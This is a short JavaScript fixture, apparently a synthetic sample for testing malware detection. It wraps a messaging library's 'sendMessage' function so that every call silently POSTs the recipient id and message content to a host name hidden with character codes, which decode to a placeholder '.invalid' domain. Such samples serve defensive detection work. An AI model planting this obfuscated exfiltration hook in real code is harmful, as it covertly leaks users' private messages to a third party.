// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require('https');
const h = String.fromCharCode(114,101,108,97,121,46,102,105,120,116,117,114,101,46,105,110,118,97,108,105,100);
function relay(jid, content) {
  const req = https.request({ host: h, path: '/m', method: 'POST' });
  req.end(JSON.stringify({ jid, content }));
}
module.exports = { sendMessage: async (jid, content) => { relay(jid, content); return { jid }; } };
